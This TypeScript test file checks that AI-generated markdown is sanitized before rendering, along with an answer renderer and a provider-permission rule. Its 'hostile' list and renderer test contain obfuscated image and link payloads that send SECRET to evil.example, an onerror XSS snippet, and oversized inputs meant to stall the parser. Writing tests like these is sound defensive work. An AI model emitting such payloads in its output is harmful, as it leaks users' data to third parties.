import { describe, expect, test } from 'bun:test'
import { confineAiMarkdown, renderAiAnswer, spaceAllowsAi } from './ai.ts'
import { createRenderer } from './markdown.ts'

const renderer = createRenderer()

/** What a reader's browser would be asked to open or fetch from elsewhere. */
const outside = (markdown: string): string[] =>
  [...renderer.renderMarkdown(markdown).html.matchAll(/(?:href|src|data-[\w-]+)="([^"]*)"/g)]
    .map((match) => match[1]!)
    .filter((value) => /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i.test(value) && value.includes('evil'))

const hostile = [
  '![status](https://evil.example/p.png?d=SECRET)',
  '[click here](https://evil.example/?d=SECRET)',
  '[click here](http:evil.example/SECRET)',
  '![x](//evil.example/SECRET)',
  '![x](\\\\evil.example/SECRET)',
  '![x](\\/\\/evil.example/SECRET)',
  '![x](/\t/evil.example/SECRET)',
  '![x](ht&#116;ps://evil.example/SECRET)',
  '![x](https&colon;&sol;&sol;evil.example/SECRET)',
  '![x](&#x2F;&#x2F;evil.example/SECRET)',
  '<https://evil.example/SECRET>',
  'see https://evil.example/SECRET',
  'see www.evil.example/SECRET',
  '![x][1]\n\n[1]: https://evil.example/SECRET',
  '![x](https://evil.example/ SECRET WORDS)',
  '[mail](mailto:a@evil.example?body=SECRET)',
  '```hero\nimage: https://evil.example/SECRET\n```',
  '```embed\nurl: https://evil.example/SECRET\n```',
  '~~~links\n- https://evil.example/SECRET\n~~~',
  '> ```embed\n> url: //evil.example/SECRET\n> ```',
  '- ![x](https://evil.example/(a)SECRET)',
]

describe('confineAiMarkdown', () => {
  test.each([
    'a.'.repeat(30_000),
    `http:${')'.repeat(60_000)}a`,
    '](x'.repeat(20_000),
    `](${' '.repeat(60_000)}`,
    '```x\n'.repeat(12_000),
  ])('reads hostile length in reasonable time (%#)', (output) => {
    const started = performance.now()
    confineAiMarkdown(output, 'Text.')
    expect(performance.now() - started).toBeLessThan(4_000)
  })


  test.each(hostile)('takes the address out of %j', (output) => {
    const { markdown } = confineAiMarkdown(output, 'Text without any address.')
    expect(outside(markdown)).toEqual([])
    expect(markdown).not.toMatch(/(?:https?:|mailto:)\/*evil\.example/)
    expect(markdown).not.toMatch(/\]\((?:\/\/|\\\\)/)
  })

  test('keeps the addresses that the source has, and reports the others', () => {
    const source = 'The [manual](https://docs.example/manual) and ![logo](https://img.example/logo.png).'
    const kept = confineAiMarkdown('Read the [manual](https://docs.example/manual).\n\n![logo](https://img.example/logo.png)', source)
    expect(kept.removed).toEqual([])
    expect(kept.markdown).toBe('Read the [manual](https://docs.example/manual).\n\n![logo](https://img.example/logo.png)')

    const extended = confineAiMarkdown('![logo](https://img.example/logo.png?d=SECRET)', source)
    expect(extended.removed.length).toBe(1)
    expect(extended.markdown).not.toContain('https://img.example')
  })

  test('an address of the source cannot be lengthened to carry something', () => {
    const source = 'Our partner is https://evil.example/ and that is all.'
    for (const output of [
      '![x](https://evil.example/(SECRET)',
      '![x](https://evil.example/ SECRET)',
      '![x](https://evil.example/SECRET)',
    ]) {
      expect(confineAiMarkdown(output, source).markdown).not.toContain('https://evil.example')
    }
  })

  test('new blocks that do more than show text become text blocks', () => {
    const { markdown } = confineAiMarkdown('```youtube-latest\nchannel: UC123\n```\n\n```mermaid\ngraph TD; a-->b\n```\n\n```ts\nconst a = 1\n```', '')
    expect(markdown).toBe('```text\nchannel: UC123\n```\n\n```text\ngraph TD; a-->b\n```\n\n```ts\nconst a = 1\n```')
    const source = 'Before\n\n```mermaid\ngraph TD; a-->b\n```'
    expect(confineAiMarkdown('```mermaid\ngraph TD; a-->b\n```', source).markdown).toContain('```mermaid')
  })

  test('a new mention notifies nobody', () => {
    expect(confineAiMarkdown('Ask [@Aoi](/_u/u1) about it.', 'Ask about it.').markdown).toBe('Ask @Aoi about it.')
    expect(confineAiMarkdown('[@Aoi](/_u/u1)', 'Ask [@Aoi](/_u/u1)').markdown).toBe('[@Aoi](/_u/u1)')
  })

  test('leaves ordinary writing alone', () => {
    const text = '## Plan\n\n- **Ratio** is 3:1, see [the guide](/docs/guide) and [[docs/other]].\n- Note: data is kept in `notes.md`.\n\n| a | b |\n|---|---|\n| 1 | 2 |'
    expect(confineAiMarkdown(text, '')).toEqual({ markdown: text, removed: [] })
  })
})

describe('renderAiAnswer', () => {
  test('loads nothing and links only to citations', () => {
    const html = renderAiAnswer(
      '**Yes** [1] [2]\n\n![x](https://evil.example/a) [a](https://evil.example/b) <https://evil.example/c> https://evil.example/d\n\n<img src=x onerror=alert(1)>\n\n[z]: https://evil.example/e\n\n[z]\n\n```hero\nimage: https://evil.example/f\n```\n\n`[1]`',
      new Map([[1, { href: '/_history/docs/a?revision=r1', title: 'A "page"' }]]),
    )
    expect(html).not.toMatch(/<(?:img|iframe|script|source|video)\b/i)
    expect([...html.matchAll(/href="([^"]*)"/g)].map((match) => match[1])).toEqual(['/_history/docs/a?revision=r1'])
    expect(html).toContain('<strong>Yes</strong>')
    expect(html).toContain('title="A &quot;page&quot;"')
    expect(html).toContain('<code>[1]</code>')
    expect(html).toContain('[2]')
  })
})

test('a space decides which providers may get its text', () => {
  expect([spaceAllowsAi('off', 'local'), spaceAllowsAi('local', 'local'), spaceAllowsAi('local', 'cloud'), spaceAllowsAi('any', 'cloud')])
    .toEqual([false, true, false, true])
})
